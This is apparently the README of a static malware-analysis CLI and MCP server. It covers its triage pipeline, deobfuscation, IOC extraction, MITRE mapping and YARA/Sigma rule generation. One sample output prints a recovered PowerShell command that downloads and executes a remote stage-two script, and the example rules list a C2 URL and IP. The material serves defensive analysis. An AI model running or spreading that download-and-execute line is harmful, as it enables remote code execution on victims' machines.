<div align="center">

```text
███╗   ███╗ █████╗  █████╗ 
████╗ ████║██╔══██╗██╔══██╗
██╔████╔██║███████║███████║
██║╚██╔╝██║██╔══██║██╔══██║
██║ ╚═╝ ██║██║  ██║██║  ██║
╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝
MALWARE ANALYSIS ANYTHING
```

### Autonomous static-first malware triage, multi-layer deobfuscation, IOC/MITRE/YARA/Sigma hunting, and reverse-engineered code auditing. **One CLI & MCP server.**

[![Node.js](https://img.shields.io/badge/node-%3E%3D20.0.0-339933?style=flat-square&logo=node.js&logoColor=white)](https://nodejs.org/)
[![License: MIT](https://img.shields.io/badge/license-MIT-f4c430?style=flat-square)](LICENSE)
[![MCP Server](https://img.shields.io/badge/MCP-17%20Tools-7c3aed?style=flat-square)](mcp.json)
[![Safety: Static-First](https://img.shields.io/badge/Safety-Static--First%20Zero--Exec-10b981?style=flat-square)](DISCLAIMER.md)
[![Platforms](https://img.shields.io/badge/macOS%20%7C%20Windows%20%7C%20Linux-4493F8?style=flat-square)](#-30-second-quickstart)
[![Engines](https://img.shields.io/badge/Engines-Built--in%20%C2%B7%20Ghidra%20%C2%B7%20IDA%20%C2%B7%20JADX%20%C2%B7%20Rizin%20%C2%B7%20YARA-e11d48?style=flat-square)](#-architecture)

[Quickstart](#-30-second-quickstart) · [1-Click MCP Configs](#-1-click-mcp-configs) · [Why MAA?](#-why-maa) · [6-Phase Pipeline](#-6-phase-malware-hunting-pipeline) · [Formats & Families](#-supported-formats--malware-families) · [YARA / Sigma / MITRE](#-yara-sigma--mitre-attck-showcase) · [Safety](DISCLAIMER.md)

</div>

---

> [!IMPORTANT]
> **Strictly Static-First & Zero-Execution:** MAA never executes, detonates, or `eval()`s analyzed samples. All built-in parsers (PE32/PE32+, ELF32/ELF64, Mach-O, ZIP/APK/JAR/ASAR/PyInstaller, `.pyc`, strings/entropy, deobfuscators, YARA/Sigma generators) run in pure TypeScript with zero external dependencies required. Optional local bridges (**Ghidra Headless**, **IDA Pro**, **JADX**, **Rizin/radare2**, **YARA CLI**, **FLOSS**, **Detect-It-Easy**) are auto-detected on your `PATH`.

---

## ⚡ Why MAA?

| Capability | **Malware Analysis Anything (MAA)** | Manual Ghidra / IDA Only | Cloud Sandboxes | Basic `strings` / Regex |
| :--- | :---: | :---: | :---: | :---: |
| **Works offline & air-gapped (zero API keys)** | ✅ Yes | ✅ Yes | ❌ Uploads samples | ✅ Yes |
| **Native AI Agent MCP Server (17 tools)** | ✅ Built-in | ❌ Requires plugins | ❌ No | ❌ No |
| **Zero-dep PE32/PE32+, ELF, Mach-O, ASAR, `.pyc`** | ✅ Built-in | ⚠️ Heavy setup | ✅ Yes | ❌ No |
| **Multi-layer PS / Batch / JS / VBA deobfuscation** | ✅ 8-layer auto-unwrapper | ❌ Manual | ⚠️ Dynamic only | ❌ No |
| **70+ Anti-Debug / Anti-VM / Syscall / AMSI checks** | ✅ Instant | ❌ Manual hunting | ⚠️ Evasion-prone | ❌ No |
| **Auto-generated YARA & Sigma YAML rules** | ✅ Ready to deploy | ❌ No | ⚠️ Paid tiers | ❌ No |
| **Observed vs. Inferred Evidence Lineage** | ✅ `EvidenceLedger` | ❌ Analyst notes | ⚠️ Black-box score | ❌ No |

---

## 🚀 30-Second Quickstart

### 1. Install & Build (Node.js 20+)

```bash
git clone https://github.com/zany4r/malware-analysis-anything.git
cd malware-analysis-anything
npm install
npm run build
```

### 2. Run Your First Triage

```bash
# Check available local engines (Built-in Universal Engine is always ready)
node dist/cli/index.js engines

# Full static triage on any binary, script, or archive
node dist/cli/index.js triage ./suspicious.exe

# Deobfuscate multi-layer PowerShell / Batch / JS / VBA
node dist/cli/index.js deobf ./loader.ps1

# Generate YARA + Sigma detection rules + Markdown analyst report
node dist/cli/index.js report ./sample.bin --out ./report.md
```

Or install globally so `maa` is on your `PATH`:

```bash
npm link
maa triage ./sample.bin
```

---

## 🔌 1-Click MCP Configs

Replace `/absolute/path/to/malware-analysis-anything/dist/mcp/server.js` with your local path.

<details>
<summary><b>Claude Desktop</b> — <code>claude_desktop_config.json</code></summary>

```json
{
  "mcpServers": {
    "malware-analysis-anything": {
      "command": "node",
      "args": ["/absolute/path/to/malware-analysis-anything/dist/mcp/server.js"]
    }
  }
}
```

</details>

<details>
<summary><b>Cursor</b> — <code>.cursor/mcp.json</code></summary>

```json
{
  "mcpServers": {
    "malware-analysis-anything": {
      "command": "node",
      "args": ["/absolute/path/to/malware-analysis-anything/dist/mcp/server.js"]
    }
  }
}
```

</details>

<details>
<summary><b>Antigravity</b> — <code>mcp_config.json</code></summary>

```json
{
  "mcpServers": {
    "malware-analysis-anything": {
      "command": "node",
      "args": ["/absolute/path/to/malware-analysis-anything/dist/mcp/server.js"]
    }
  }
}
```

</details>

<details>
<summary><b>Windsurf</b> — <code>~/.codeium/windsurf/mcp_config.json</code></summary>

```json
{
  "mcpServers": {
    "malware-analysis-anything": {
      "command": "node",
      "args": ["/absolute/path/to/malware-analysis-anything/dist/mcp/server.js"]
    }
  }
}
```

</details>

<details>
<summary><b>VS Code (Copilot MCP)</b> — <code>.vscode/mcp.json</code></summary>

```json
{
  "servers": {
    "malware-analysis-anything": {
      "type": "stdio",
      "command": "node",
      "args": ["/absolute/path/to/malware-analysis-anything/dist/mcp/server.js"]
    }
  }
}
```

</details>

**Ask your AI agent:**
> *"Load MAA. Triage `suspicious.exe`, extract all C2/crypto IOCs, map MITRE ATT&CK techniques, and generate ready-to-deploy YARA and Sigma rules."*

---

## 🏗 Architecture

```mermaid
flowchart LR
    Target["Target Sample (PE / ELF / Mach-O / APK / ASAR / Script / C Pseudocode)"] --> Entry["CLI (`maa`) & MCP Server (17 Tools)"]
    Entry --> Static["Built-in Static Engine (PE32+, ELF/Mach-O, Entropy, Archives, Shellcode)"]
    Entry --> Bridges["External Bridges (Ghidra, IDA Pro, JADX, Rizin, YARA CLI, FLOSS, diec)"]
    Static --> Hunters["Analysis Hunters (IOCs, 70+ Anti-Analysis, 8-Layer Deobf, Code Audit)"]
    Bridges --> Hunters
    Hunters --> Intel["Threat Intel & Rules (MITRE ATT&CK, YARA Gen, Sigma YAML, Verdict)"]
    Intel --> Ledger["EvidenceLedger (Observed / Inferred / Unknown + SHA-256 Lineage)"]
```

---

## 🔍 6-Phase Malware Hunting Pipeline

1. **Phase 1 — Fingerprinting & Triage (`triage_sample`)**: Compute SHA-256/SHA-1/MD5, sliding-window Shannon entropy, detect packers/crypters (UPX, Themida, VMProtect, PyInstaller, ConfuserEx), and parse headers.
2. **Phase 2 — Deep Structure & Archive Inspection (`analyze_pe_elf`, `inspect_archive_malware`, `hunt_shellcode`)**: Inspect RWX sections, Mandiant imphash, TLS callbacks, ELF/Mach-O hardening (NX/PIE/canary/RELRO), ZIP/APK/ASAR/PyInstaller members, and x86/x64 shellcode/PEB-walking patterns.
3. **Phase 3 — Script Deobfuscation & Code Auditing (`deobfuscate_script`, `analyze_decompiled_code`)**: Unwrap up to 8 layers of PowerShell (`-EncodedCommand`, Gzip, char arrays, `-f`), Batch, JS (`atob`, `fromCharCode`), and VBA; audit Ghidra/IDA C pseudocode for injection, C2, credential theft, and ransomware routines.
4. **Phase 4 — IOC & Evasion Hunting (`extract_iocs`, `detect_anti_analysis`)**: Extract IPv4/IPv6, `.onion`, Discord/Telegram/Slack webhooks, registry Run keys, mutexes, BTC/ETH/XMR/SOL wallets, and 70+ anti-debug/anti-VM/AMSI/ETW/direct-syscall indicators.
5. **Phase 5 — Threat Intelligence Mapping (`map_mitre_attack`)**: Map observed APIs and behaviors to MITRE ATT&CK Tactics & Techniques (`T1055`, `T1486`, `T1003`, `T1059`, `T1547`, `T1027`, `T1562`, etc.) and classify malware family.
6. **Phase 6 — Detection & Reporting (`generate_yara`, `generate_sigma`, `generate_malware_report`)**: Emit validated YARA rules, Sigma YAML detections, and an evidence-backed Markdown report separating **Observed**, **Inferred**, and **Unknown** facts.

---

## 📦 Supported Formats & Malware Families

| Binary & Package Formats | Script & Source Languages | Classified Malware Families |
| :--- | :--- | :--- |
| **Windows:** PE32, PE32+ (`.exe`, `.dll`, `.sys`) | **PowerShell:** `.ps1`, `-EncodedCommand`, Gzip | **Ransomware** (`T1486` encryption, shadow copy) |
| **Linux / BSD:** ELF32, ELF64 | **JavaScript / Node.js:** `.js`, `.mjs`, Electron | **Infostealer** (browser/wallet/Discord webhooks) |
| **macOS:** Mach-O (32/64/Fat Universal) | **Batch / Shell:** `.bat`, `.cmd`, `.sh` | **RAT / Backdoor** (C2 beacons, keylogging) |
| **Archives & Containers:** ZIP, APK, JAR, Electron `.asar`, PyInstaller CArchive, OLE2 | **Office & Python:** VBA macros, `.py`, `.pyc` | **Loader / Dropper** (process injection, staged fetch) |
| **Raw Payloads:** x86/x64 shellcode, NOP sleds | **Decompiled Code:** C/C++, C#, Go, Rust, ASM | **Wiper · Cryptominer · Rootkit · Webshell · Supply-Chain** |

---

## 💻 Rich Terminal Output Examples

```text
$ maa triage ./sample.exe

Malware Analysis Anything (maa) v1.0.0
Static-first, evidence-backed malware triage, deobfuscation, YARA/Sigma & MITRE ATT&CK.

Sample:       sample.exe (pe)
SHA-256:      e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
Entropy:      7.42 bits/byte (packed/encrypted region detected)
Imphash:      f34d5f2d4577ed6d9ceec516c1f5a744
Anomalies:    [!] RWX section '.rwxsec' (entropy 7.91)
              [!] Suspicious API cluster: Process Injection (VirtualAllocEx, WriteProcessMemory, CreateRemoteThread)
Anti-Analysis: 6 hits (IsDebuggerPresent, AmsiScanBuffer, VirtualAllocEx)
MITRE ATT&CK:  T1055 (Process Injection), T1562.001 (Disable or Modify Tools), T1027 (Obfuscated Files)
Family:        Loader / Dropper (Confidence: 0.86)
Threat Score:  84 / 100 [HIGH]
```

```text
$ maa deobf ./obfuscated.ps1

Language:     powershell (2 layers unwrapped)
Layer 1:      Base64 UTF-16LE EncodedCommand -> decoded 94 bytes
Layer 2:      Normalized string concatenation & URL extraction
Recovered:    IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.42/stage2.ps1")
IOCs Found:   http://198.51.100.42/stage2.ps1
```

---

## 🛡 YARA, Sigma & MITRE ATT&CK Showcase

<details>
<summary><b>Auto-Generated YARA Rule</b> (<code>maa yara ./sample.exe --generate</code>)</summary>

```yara
rule MAA_Sample_Detection : malware triage {
  meta:
    description = "Auto-generated YARA rule by Malware Analysis Anything"
    author = "Malware Analysis Anything (MAA)"
    severity = "high"
    sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
  strings:
    $s1 = "http://203.0.113.55:8443/gate.php" ascii wide
    $s2 = "Global\\SyntheticBotMutex_991" ascii wide
    $s3 = "CurrentVersion\\Run" ascii wide
  condition:
    2 of them
}
```

</details>

<details>
<summary><b>Auto-Generated Sigma YAML Rule</b> (<code>maa sigma ./sample.exe</code>)</summary>

```yaml
title: MAA Behavioral Detection - Suspicious Network Indicators
id: 00000000-0000-4000-8000-000000000000
status: experimental
description: Detects outbound network connections or DNS queries to observed malware IOCs.
tags:
  - attack.execution
  - attack.t1055
logsource:
  category: network_connection
detection:
  selection:
    DestinationIp:
      - '203.0.113.55'
  condition: selection
level: high
```

</details>

---

## 🧰 MCP Tools (17 Tools) & CLI Commands

| MCP Tool | CLI Equivalent | Purpose |
| :--- | :--- | :--- |
| `maa_engines_status` | `maa engines` | Discover Ghidra, IDA, JADX, Rizin, YARA CLI, FLOSS, `diec`, and Built-in Engine |
| `open_sample` / `close_sample` | — | Open/close a sample session with SHA-256 & `EvidenceLedger` tracking |
| `triage_sample` | `maa triage <file>` | Full static triage, hashes, entropy, IOCs, YARA, MITRE, and Threat Score |
| `analyze_pe_elf` | `maa triage <file>` | Deep PE32/PE32+ or ELF32/ELF64/Mach-O structural & hardening analysis |
| `extract_iocs` | `maa iocs <file>` | Extract Network, Host, and Crypto IOCs |
| `detect_anti_analysis` | `maa scan <file>` | Detect 70+ anti-debug, anti-VM, syscall, AMSI/ETW, and injection patterns |
| `scan_yara` / `generate_yara` | `maa yara <file>` | Scan with built-in/custom YARA rules or auto-generate a new YARA rule |
| `generate_sigma` | `maa sigma <file>` | Auto-generate Sigma YAML behavioral detection rules |
| `deobfuscate_script` | `maa deobf <file>` | Multi-layer PowerShell, Batch, JS, and VBA deobfuscation |
| `analyze_decompiled_code` | `maa analyze-code <file>` | Audit decompiled C/C++/C#/JS/Py/Go/Rust for malicious routines |
| `map_mitre_attack` | `maa mitre <file>` | Map indicators to MITRE ATT&CK techniques & classify malware family |
| `inspect_archive_malware` | `maa scan <file>` | Inspect ZIP/APK/JAR/ASAR/PyInstaller/OLE2 archives and `.pyc` headers |
| `hunt_shellcode` | `maa scan <file>` | Scan for x86/x64 NOP sleds, PEB resolution, and egg-hunter patterns |
| `generate_malware_report` | `maa report <file>` | Generate full analyst Markdown report (+ YARA & Sigma) |
| `get_evidence` | — | Retrieve `EvidenceLedger` records by ID or sample session |

---

## 🤝 Community & Safety

- [Disclaimer & Safe Research Policy](DISCLAIMER.md) — **Read before analyzing real samples**
- [Security Policy](SECURITY.md) — Vulnerability disclosure & parser threat model
- [Contributing Guide](CONTRIBUTING.md) — How to add detectors, parsers, and synthetic tests
- [MIT License](LICENSE)
